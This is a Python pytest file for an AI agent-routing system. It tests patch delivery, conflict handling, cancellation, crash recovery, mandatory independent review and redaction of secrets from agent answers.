    assert (here.repository / "docs" / "README.md").read_text() == (
        "The monitoring role checks the disks.\n"
    )
    assert (here.repository / "docs" / "a.md").read_text() == "Alpha, the person's.\n"
    assert _git(here.repository, "status", "--porcelain") == "M docs/README.md"


def test_a_change_of_the_person_s_that_clashes_leaves_the_tree_as_it_was_and_returns_the_patch(
    here: Machine,
) -> None:
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    readme = here.repository / "docs" / "README.md"
    readme.write_text("The monitoring role checks the discs.\n")
    (here.repository / "docs" / "a.md").write_text("Alpha, the person's own.\n")
    before = _seen(here.repository)
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "conflicted"
    assert result.delivery.conflicts == ("docs/README.md",) and result.delivery.paths == ()
    [blocker] = result.blockers
    assert blocker.code == "delivery_conflict"
    assert result.patch is not None and result.patch.file is not None
    assert f"to apply it in {here.repository}, git add" in blocker.message
    assert blocker.message.endswith(f"then: git apply --3way {result.patch.file}")
    # Nothing was written: the person's changes are as they were.
    assert _seen(here.repository) == before
    assert readme.read_text() == "The monitoring role checks the discs.\n"
    # The patch file applies three ways, as the blocker says, and leaves the conflict there.
    _git(here.repository, "add", "docs/README.md")
    with pytest.raises(subprocess.CalledProcessError):
        _git(here.repository, "apply", "--3way", result.patch.file)
    assert "<<<<<<<" in readme.read_text()


def test_a_run_whose_pinned_commit_is_gone_dispatches_nothing(here: Machine) -> None:
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    pinned = _git(here.repository, "rev-parse", "HEAD")
    # The person rewrote history and let git forget the old commits.
    _git(here.repository, "checkout", "-q", "--orphan", "rewritten")
    _git(here.repository, "commit", "-q", "-m", "rewritten")
    _git(here.repository, "branch", "-D", "master")
    _git(here.repository, "reflog", "expire", "--expire=now", "--all")
    _git(here.repository, "gc", "-q", "--prune=now")
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and not result.agent_runs
    assert result.error is not None and pinned[:12] in result.error.message
    assert not (here.state / "runs" / submitted.run_id / "work").exists()


def test_a_cancelled_run_ends_cancelled_and_offers_nothing(here: Machine) -> None:
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    cancel = threading.Event()
    cancel.set()
    here.run(submitted.run_id, cancel)
    status = here.served.status(submitted.run_id)
    assert status.state in (RunState.CANCELLED, RunState.FAILED)
    cancelled = here.served.submit(here.request("Fix the typo in docs/README.md.", key="key-0002"))
    here.served.cancel(cancelled.run_id)
    here.run(cancelled.run_id)
    assert here.served.status(cancelled.run_id).state is RunState.CANCELLED


def test_a_run_another_caller_asks_for_is_not_found(here: Machine) -> None:
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    other = Served(
        here.ledger,
        Configuration(ConfigStore(here.directory)),
        Principal(id="bob", tenant="acme", auth="local_process"),
        lambda: datetime.now(UTC),
        accepted=lambda _: None,
        cancelled=lambda _: None,
        seen=lambda: None,
    )
    with pytest.raises(Refused) as missing:
        other.status(submitted.run_id)
    assert missing.value.error.code.value == "not_found"


def test_a_run_under_way_when_its_supervisor_ended_is_failed_on_the_next_start(
    here: Machine,
) -> None:
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.ledger.start(submitted.run_id, NOW)
    file = SqliteUsageStore(here.state / USAGE_FILE)
    store = ConfigStore(here.directory).current
    versions = ConfigVersions(
        router="0",
        registry=store.registry.version,
        trusted_policy=store.trusted.version,
        project_config="0",
        project_policy="0",
    )
    later = SqliteStore(file, {}, versions, workspace_root).open()
    later.recover(NOW, lambda *_: "unknown")
    alice = Caller(Principal(id="alice", tenant="acme", auth="local_process"))
    status = later.status(alice, submitted.run_id, NOW)
    assert status.state is RunState.FAILED
    # The old opening may not write any more.
    with pytest.raises(Exception, match="taken it over"):
        here.ledger.progress(submitted.run_id, NOW, "dispatch", "late")


@pytest.mark.parametrize(
    ("said", "document"),
    [
        ('{"a": 1}', '{"a": 1}'),
        ('```json\n{"a": 1}\n```', '{"a": 1}'),
        ('Here it is: {"a": {"b": 2}} done', '{"a": {"b": 2}}'),
        ("no document", None),
        (None, None),
    ],
)
def test_a_model_s_answer_is_read_as_its_one_document(
    said: str | None, document: str | None
) -> None:
    assert answer_document(said) == document


# --- round 1 of the review: the hand-over, the terms, the questions, the runner -----------------


#: Codex bound besides, approving every review it is asked: a plan of two writers is split, and
#: each part's work and all of it are reviewed by another manufacturer (ADR 0022).
REVIEWS: dict[str, Any] = {
    "out_if": [
        {
            "seen": "You review the work of other models",
            "out": [
                clients.CODEX_STARTED,
                clients.CODEX_TURN,
                clients.codex_item("agent_message", text='{"verdict": "approve", "findings": []}'),
                clients.codex_done(),
            ],
        }
    ]
}


def _codex_reviews_to_medium(models: dict[str, Any]) -> None:
    """Codex qualified only to review, up to medium risk: high work has no reviewer."""
    for model in models["models"]:
        if model["id"] == "gpt-codex":
            model["qualifications"] = [
                {**one, "max_risk": "medium"}
                for one in model["qualifications"]
                if one["role"] == "reviewer"
            ]


def _plan(*nodes: dict[str, Any]) -> dict[str, Any]:
    return {"contract_version": "1", "nodes": list(nodes), "rationale": "Steps in order."}


def _writer(name: str, instructions: str, *, after: tuple[str, ...] = ()) -> dict[str, Any]:
    return {
        "id": name,
        "role": "implementer",
        "title": f"Step {name}",
        "instructions": instructions,
        "write_scope": ["docs/a.md"],
        "capabilities": ["edit-files"],
        "depends_on": list(after),
    }


def _nodes(result: Any) -> list[str]:
    return [one.node for one in result.agent_runs]


def test_a_final_diff_too_large_to_be_assessed_is_held_at_high_risk(tmp_path: Path) -> None:
    text = "".join(f"Line {number} of an ordinary document.\n" for number in range(40_000))
    here = machine(tmp_path, writes={"docs/README.md": text})
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # No classifier could be shown the diff: no claim, at least high, and the gate asks for
    # the review that risk requires. The patch is there.
    assert _nodes(result) == ["classify", "implement"]
    assert result.risk is not None and result.risk.effective.risk == "high"
    assert result.status == "blocked" and result.patch is not None
    assert "missing_independent_review" in [blocker.code for blocker in result.blockers]


def _withdrawn(here: Machine, after: str) -> None:
    """The configuration stops letting the run go on once a dispatch of ``after`` has ended."""
    gone = threading.Event()
    refresh, settle = here.configuration.refresh, here.budgets.settle

    def refreshed(run: Any) -> Any:
        return None if gone.is_set() else refresh(run)

    def settled(run_id: str, agent_run: Any, now: datetime, **options: Any) -> Any:
        account = settle(run_id, agent_run, now, **options)
        if agent_run.node == after:
            gone.set()
        return account

    here.configuration.refresh = refreshed  # type: ignore[method-assign]
    here.budgets.settle = settled  # type: ignore[method-assign]


def test_a_plan_is_not_offered_under_terms_withdrawn_after_the_classifier(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    _withdrawn(here, "classify")
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", mode="plan"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.plan is None
    assert result.error is not None and result.error.code == "policy_denied"


def test_a_patch_is_not_accepted_under_terms_withdrawn_after_the_last_question(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    _withdrawn(here, "reassess")
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.gate is None
    assert [blocker.code for blocker in result.blockers] == ["policy_denied"]
    # The work done is handed over all the same, as a patch file and never into the tree.
    assert result.patch is not None and result.patch.file is not None
    assert result.delivery is None
    assert (here.repository / "docs" / "README.md").read_text().endswith("teh disks.\n")
    _no_branch(here)


def test_a_submission_is_pinned_to_the_operator_s_documents_as_they_are_now(
    here: Machine,
) -> None:
    trusted = here.directory / TRUSTED_POLICY_FILE
    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    _yaml(trusted, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    identity = here.ledger.identity(submitted.run_id)
    assert identity.config_versions.trusted_policy.startswith("99")


def test_the_runner_takes_each_end_once_whenever_it_comes() -> None:
    from concurrent.futures import Future

    from agent_router.ledger import executor as executing

    runner = object.__new__(executing._Runner)
    first: Future[Any] = Future()
    second: Future[Any] = Future()
    runner._started = [first, second]
    first.set_result("first")

    def waited(futures: Any, **_: Any) -> Any:
        # The second ends after the set of ends was read.
        second.set_result("second")
        return {first}, {second}

    original = executing.concurrent.futures.wait
    executing.concurrent.futures.wait = waited  # type: ignore[assignment]
    try:
        assert runner.wait() == ["first"]
    finally:
        executing.concurrent.futures.wait = original
    assert runner._started == [second]
    assert runner.wait() == ["second"]
    assert runner.wait() == []


class _Raising:
    """Claude Code, except that a question of one node fails in the router's own code."""

    name = "claude-code"

    def __init__(self, node: str) -> None:
        self._node = node
        self._real = ClaudeCode()

    def capabilities(self) -> Any:
        return self._real.capabilities()

    def ready(self, seat: Any, scratch: Path) -> Any:
        return self._real.ready(seat, scratch)

    def execute(self, seat: Any, task: Any, **options: Any) -> Any:
        if task.run.node == self._node:
            raise OSError("the adapter's pipe broke")
        return self._real.execute(seat, task, **options)


def test_a_question_that_fails_after_its_launch_is_uncertain_and_the_run_ends(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, adapters={"claude-code": lambda: _Raising("classify")})
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    asked = [one for one in result.agent_runs if one.node == "classify"]
    assert asked and {one.state for one in asked} == {"uncertain"}
    # Without the classifier's claim the risk is high; the run ends, its budget too.
    assert result.risk is not None and result.risk.effective.risk == "high"
    account = here.budgets.account(submitted.run_id)
    assert account.ended is not None and not account.running
    assert all(hold.launched for hold in account.holds)


def test_a_question_held_before_is_never_asked_again(tmp_path: Path) -> None:
    here = machine(tmp_path)
    reserve, settle = here.budgets.reserve, here.budgets.settle

    def replayed(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        if agent_run.node != "classify":
            return held
        # As if an earlier attempt of the same name had been held, and had ended since.
        ended = agent_run.model_copy(
            update={
                "state": "cancelled",
                "error": NormalizedError(code="cancelled", message="earlier", retryable=False),
                "finished_at": datetime.now(UTC),
            }
        )
        settle(run_id, ended, datetime.now(UTC))
        return type(held)(held.hold, "replay")

    here.budgets.reserve = replayed  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status in ("completed", "blocked")
    asked = [seen for seen in clients.seen(here.program) if "claude-haiku-5-5" in seen["arguments"]]
    assert not [seen for seen in asked if "--print" in seen["arguments"]]


def test_work_on_the_run_branch_is_handed_over_when_a_later_step_fails(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: polish docs/a.md.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "exit": 3},
        ],
        codex=REVIEWS,
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked", result.error
    assert {one.node: one.state for one in result.agent_runs}["first"] == "succeeded"
    assert result.patch is not None and result.gate is None
    head = result.patch.subject.head_revision
    assert _run_git(
        here, submitted.run_id, "diff", "--name-only", result.patch.subject.base_revision, head
    ) == ("docs/a.md")
    [kept] = here.ledger.artifacts(submitted.run_id)
    assert kept.digest == result.patch.subject.diff_digest
    # Work of a run blocked half way is a patch file; it never reaches the working tree.
    assert result.delivery is None and result.patch.file is not None
    assert (here.repository / "docs" / "a.md").read_text() == "Alpha has a typo: teh.\n"
    _no_branch(here)


def test_work_that_undoes_itself_changed_nothing(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: put docs/a.md back.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "writes": {"docs/a.md": "Alpha has a typo: teh.\n"}},
        ],
        codex=REVIEWS,
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert [one.state for one in result.agent_runs if one.workspace.writable] == [
        "succeeded",
        "succeeded",
    ]
    assert result.status == "blocked" and result.patch is None
    assert [blocker.code for blocker in result.blockers] == ["no_change"]


def test_what_an_investigator_found_is_given_to_the_step_that_depends_on_it(
    tmp_path: Path,
) -> None:
    look = {
        "id": "look",
        "role": "investigator",
        "title": "Find the magic word",
        "instructions": "LOOK: find the word the writer needs.",
        "write_scope": [],
        "capabilities": ["read-repo"],
    }
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(look, _writer("write", "WRITE: put the word in docs/a.md.", after=("look",))),
        says_if=[{"seen": "LOOK:", "says": "The magic word is PLUGH. password=hunter2hunter2"}],
        writes_if=[{"seen": "PLUGH", "writes": {"docs/a.md": "PLUGH\n"}}],
    )
    submitted = here.served.submit(here.request("Put the word in docs/a.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.patch is not None, (result.status, result.blockers, result.error)
    [write] = [
        seen["input"]
        for seen in clients.seen(here.program)
        if seen["input"] and "WRITE:" in seen["input"]
    ]
    assert "The magic word is PLUGH." in write and "hunter2hunter2" not in write
    # What the investigator found went to the writer; the run's answer is its patch.
    assert result.answer is None


def _reader(name: str, instructions: str) -> dict[str, Any]:
    return {
        "id": name,
        "role": "investigator",
        "title": f"Look at {name}",
        "instructions": instructions,
        "write_scope": [],
        "capabilities": ["read-repo"],
    }


def test_a_run_that_only_reads_answers_with_what_its_last_steps_found(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(_reader("alpha", "ALPHA: what does docs/a.md say?"), _reader("beta", "BETA:")),
        says_if=[
            {"seen": "ALPHA:", "says": "docs/a.md says Alpha. password=hunter2hunter2"},
            {"seen": "BETA:", "says": "docs/b.md says Beta."},
        ],
    )
    before = _seen(here.repository)
    submitted = here.served.submit(here.request("What do the documents in docs say?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # The answer is the session's answer: no patch, no gate, nothing written.
    assert result.patch is None and result.gate is None and result.delivery is None
    assert result.answer is not None and result.answer.nodes == ("alpha", "beta")
    text = result.answer.text
    assert text.startswith("## Look at alpha\n\ndocs/a.md says Alpha.")
    assert "## Look at beta\n\ndocs/b.md says Beta." in text
    assert "hunter2hunter2" not in text
    assert _seen(here.repository) == before


def test_a_split_run_that_changed_nothing_answers_only_with_its_reviews_on_record(
    tmp_path: Path,
) -> None:
    """Two writers that found nothing to change, and a reader that answered: the answer is
    the reader's, never a review's, and the run completes with an approval of each piece of
    work the split owes a review of (ADR 0022). A copy without them is no completed run."""
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "Write FIRST only if docs/a.md has no title."),
            _writer("second", "Write SECOND only if docs/a.md has no end.", after=("first",)),
            {
                **_reader("count", "COUNT: how many headings has docs/a.md?"),
                "depends_on": ["second"],
            },
        ),
        says_if=[{"seen": "COUNT:", "says": "docs/a.md has no headings."}],
        # Codex reviews, and answers the count when it takes it.
        codex={
            "out_if": [
                *REVIEWS["out_if"],
                {
                    "seen": "COUNT:",
                    "out": [
                        clients.CODEX_STARTED,
                        clients.CODEX_TURN,
                        clients.codex_item("agent_message", text="docs/a.md has no headings."),
                        clients.codex_done(),
                    ],
                },
            ]
        },
    )
    submitted = here.served.submit(here.request("Check docs/a.md and count its headings."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.patch is None and result.gate is None
    assert result.answer is not None and result.answer.nodes == ("count",)
    reviewed = {run.node for run in result.agent_runs if run.node.startswith("review")}
    assert reviewed == {"review-first", "review"}
    document = result.model_dump(mode="json")
    TaskResult.parse(document)
    # Without the reviews' opinions: no completed run.
    with pytest.raises(ValidationError, match="without the approval"):
        TaskResult.parse({**document, "reviews": []})
    # Nor is the review of all the work the answer, opinion or not.
    told = {**document["answer"], "nodes": ["review"]}
    with pytest.raises(ValidationError, match="read-only steps"):
        TaskResult.parse({**document, "reviews": [], "answer": told})
    # A result kept before is read as it was decided.
    TaskResult.recorded({**document, "reviews": []})


def test_a_run_that_writes_and_reads_returns_its_patch_and_its_reader_s_answer(
    tmp_path: Path,
) -> None:
    """A writer and a reader that are both last steps: the patch lands, the reader answers."""
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("write", "WRITE: replace 'teh' in docs/a.md."),
            _reader("look", "LOOK: what does docs/b.md say?"),
        ),
        says_if=[{"seen": "LOOK:", "says": "docs/b.md says Beta."}],
        writes_if=[{"seen": "WRITE:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}}],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and tell me what docs/b.md says."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.delivery is not None and result.delivery.state == "applied"
    assert (here.repository / "docs" / "a.md").read_text() == "Alpha has a typo: the.\n"
    # The writer's own account is not part of the answer: only the reader's report is.
    assert result.answer is not None and result.answer.nodes == ("look",)
    assert result.answer.text == "docs/b.md says Beta."


def test_a_reader_that_reports_nothing_is_no_answer(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(_reader("alpha", "ALPHA: what does docs/a.md say?")),
        says_if=[{"seen": "ALPHA:", "says": "  \n "}],
    )
    submitted = here.served.submit(here.request("What does docs/a.md say?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.answer is None and result.patch is None
    assert result.status == "blocked", (result.blockers, result.error)
    assert [blocker.code for blocker in result.blockers] == ["no_change"]


def test_the_titles_an_answer_is_put_under_are_made_safe_too(tmp_path: Path) -> None:
    titled = _reader("alpha", "ALPHA: what does docs/a.md say?")
    titled["title"] = "Look at alpha with password=hunter2hunter2"
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(titled, _reader("beta", "BETA:")),
        says_if=[
            {"seen": "ALPHA:", "says": "docs/a.md says Alpha."},
            {"seen": "BETA:", "says": "docs/b.md says Beta."},
        ],
    )
    submitted = here.served.submit(here.request("What do the documents in docs say?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.answer is not None and result.answer.text.startswith("## Look at alpha with")
    assert "hunter2hunter2" not in result.answer.text


def test_a_run_cancelled_once_its_patch_is_accepted_leaves_the_working_tree_alone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    here: Machine | None = None
    runs: list[str] = []
    answers: list[Any] = []

    def cancel() -> None:
        assert here is not None
        answers.append(here.served.cancel(runs[0]))

    _after_the_gate(monkeypatch, cancel)
    here = machine(tmp_path)
    before = _seen(here.repository)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    runs.append(submitted.run_id)
    here.run(submitted.run_id)
    [answer] = answers
    assert answer.effective
    result = here.served.result(submitted.run_id)
    assert result.status == "cancelled" and result.delivery is None
    assert _seen(here.repository) == before
    assert ("write-working-tree", None) not in here.ledger.run(submitted.run_id).actions


def test_a_cancellation_after_the_delivery_began_does_not_take_effect(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import executor

    deliver = executor.deliver
    here: Machine | None = None
    runs: list[str] = []
    answers: list[Any] = []

    def cancelled_first(**named: Any) -> Any:
        assert here is not None
        answers.append(here.served.cancel(runs[0]))
        return deliver(**named)

    monkeypatch.setattr(executor, "deliver", cancelled_first)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    runs.append(submitted.run_id)
    # The run as the supervisor runs it: a cancellation that takes effect stops it.
    stop = threading.Event()
    monkeypatch.setattr(here.served, "_cancelled", lambda _: stop.set())
    here.run(submitted.run_id, stop)
    [answer] = answers
    assert not answer.effective and answer.state == "running"
    assert not stop.is_set()
    result = here.served.result(submitted.run_id)
    # What the caller was told holds: the run went on, and its outcome is the delivery's.
    assert result.status == "completed" and result.delivery is not None
    assert result.delivery.state == "applied"
    fixed = "The monitoring role checks the disks.\n"
    assert (here.repository / "docs" / "README.md").read_text() == fixed
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "confirmed"


def test_a_patch_file_is_written_when_the_diff_cannot_be_kept_as_an_artifact(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import sqlite3

    def full(*_: Any) -> None:
        raise sqlite3.OperationalError("database or disk is full")

    monkeypatch.setattr(SqliteLedger, "keep_artifact", full)
    here = machine(tmp_path)
    before = _seen(here.repository)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    file = here.state / "runs" / submitted.run_id / f"{submitted.run_id}.patch"
    assert file.is_file()
    [blocker] = [one for one in result.blockers if "is not kept" in one.message]
    assert "database or disk is full" in blocker.message
    assert f"the patch is {file}" in blocker.message
    assert _seen(here.repository) == before


def test_a_file_the_person_removed_is_left_out_of_the_advice_that_applies_the_rest(
    tmp_path: Path,
) -> None:
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    _git(here.repository, "rm", "-q", "docs/b.md")
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None and result.delivery.state == "conflicted"
    assert result.delivery.conflicts == ("docs/b.md",)
    assert result.patch is not None and result.patch.file is not None
    [blocker] = result.blockers
    assert f"git apply --3way --exclude=docs/b.md {result.patch.file}" in blocker.message
    # The advice, followed: the rest of the patch is applied and the removal stays.
    _git(here.repository, "add", "docs/a.md")
    _git(here.repository, "apply", "--3way", "--exclude=docs/b.md", result.patch.file)
    assert (here.repository / "docs" / "a.md").read_text() == "a fixed\n"
    assert not (here.repository / "docs" / "b.md").exists()


def test_a_restart_ends_a_run_with_the_answer_its_readers_gave(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    undo = _stopped_after_the_patch(monkeypatch)
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("write", "WRITE: replace 'teh' in docs/a.md."),
            _reader("look", "LOOK: what does docs/b.md say?"),
        ),
        says_if=[{"seen": "LOOK:", "says": "docs/b.md says Beta."}],
        writes_if=[{"seen": "WRITE:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}}],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and tell me what docs/b.md says."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert result.answer is not None and result.answer.text == "docs/b.md says Beta."


def test_a_restart_after_the_write_s_outcome_is_recorded_ends_with_it_and_looks_no_more(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    def full(*_: Any) -> Any:
        raise OSError(28, "No space left on device")

    resolve = SqliteLedger.resolve_action

    def stopped(self: Any, run_id: str, key: Any, outcome: Any, revision: Any = None) -> Any:
        resolve(self, run_id, key, outcome, revision)
        if key == "write-working-tree":
            raise _Stopped

    monkeypatch.setattr(delivery, "_stage", full)
    monkeypatch.setattr(SqliteLedger, "resolve_action", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    # The person makes the same fix themselves before the next start.
    fixed = "The monitoring role checks the disks.\n"
    (here.repository / "docs" / "README.md").write_text(fixed)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "failed"
    assert "No space left" in result.delivery.explanation
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "absent"
    assert "after the accepted patch's delivery" in result.blockers[0].message


def test_a_restart_after_a_write_whose_account_could_not_be_kept_names_its_paths(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.contracts.lifecycle import LedgerError

    note = SqliteLedger.note
    resolve = SqliteLedger.resolve_action

    def unkept(self: Any, run_id: str, key: str, body: str) -> Any:
        if key == "handover/delivered":
            raise LedgerError(ErrorCode.INTERNAL, "the disk is full")
        return note(self, run_id, key, body)

    def stopped(self: Any, run_id: str, key: Any, outcome: Any, revision: Any = None) -> Any:
        resolve(self, run_id, key, outcome, revision)
        if key == "write-working-tree":
            raise _Stopped

    monkeypatch.setattr(SqliteLedger, "note", unkept)
    monkeypatch.setattr(SqliteLedger, "resolve_action", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "confirmed"
    assert result.status == "blocked" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "failed"
    assert result.delivery.paths == ("docs/README.md",)
    assert "recorded as confirmed" in result.delivery.explanation
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")


def test_a_failure_after_the_write_ends_the_run_with_its_patch_and_delivery(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def broken(*_: Any, **__: Any) -> None:
        raise OSError(5, "Input/output error")

    monkeypatch.setattr(Executor, "_end", broken)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.patch.file is not None and Path(result.patch.file).is_file()
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "applied"
    assert [(one.key, one.state) for one in result.external_actions] == [
        ("write-working-tree", "confirmed")
    ]
    assert result.blockers[0].code == "router_error"
    assert result.blockers[0].message.startswith("the router failed: OSError")
    assert (here.repository / "docs" / "README.md").read_text().endswith("the disks.\n")


@pytest.mark.parametrize("error", ["store", "sqlite"])
def test_an_account_of_the_delivery_that_cannot_be_kept_loses_nothing_of_the_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, error: str
) -> None:
    import sqlite3

    from agent_router.budget.store import UsageStoreError

    note = SqliteLedger.note

    def unkept(self: Any, run_id: str, key: str, body: str) -> Any:
        if key == "handover/delivered":
            raise UsageStoreError("disk I/O error") if error == "store" else sqlite3.Error("full")
        return note(self, run_id, key, body)

    monkeypatch.setattr(SqliteLedger, "note", unkept)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed" and result.patch is not None
    assert result.delivery is not None and result.delivery.state == "applied"
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "confirmed"


def test_a_second_restart_says_what_the_first_saw(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    place = delivery._place
    placed: list[str] = []

    def stopped(root: int, step: Any, stage: str, done: Any) -> None:
        if placed:
            raise _Stopped
        placed.append(stage)
        place(root, step, stage, done)

    monkeypatch.setattr(delivery, "_place", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    resolve = SqliteLedger.resolve_action

    def resolved(self: Any, run_id: str, key: Any, outcome: Any, revision: Any = None) -> Any:
        resolve(self, run_id, key, outcome, revision)
        raise _Stopped

    monkeypatch.setattr(SqliteLedger, "resolve_action", resolved)
    with pytest.raises(_Stopped):
        _restart(here)
    monkeypatch.undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None and result.delivery.state == "failed"
    assert result.delivery.paths == ("docs/a.md",) and len(result.delivery.left) == 1
    assert "while the accepted patch was written" in result.blockers[0].message
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "confirmed"
    assert (here.repository / "docs" / "b.md").read_text() == "Beta has a typo: teh.\n"


def test_a_file_found_at_a_name_the_router_chose_is_neither_its_own_nor_a_write(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    def stopped(*_: Any) -> Any:
        raise _Stopped

    monkeypatch.setattr(delivery, "_stage", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    journal = json.loads(here.ledger.read_note(submitted.run_id, "handover/delivery") or "{}")
    [stage] = [one["stage"] for one in journal["paths"].values()]
    (here.repository / stage).write_text("the person's own backup\n")
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None and result.delivery.state == "failed"
    assert result.delivery.left == () and result.delivery.unverified == (stage,)
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "uncertain"
    assert result.patch is not None
    assert (here.repository / stage).read_text() == "the person's own backup\n"


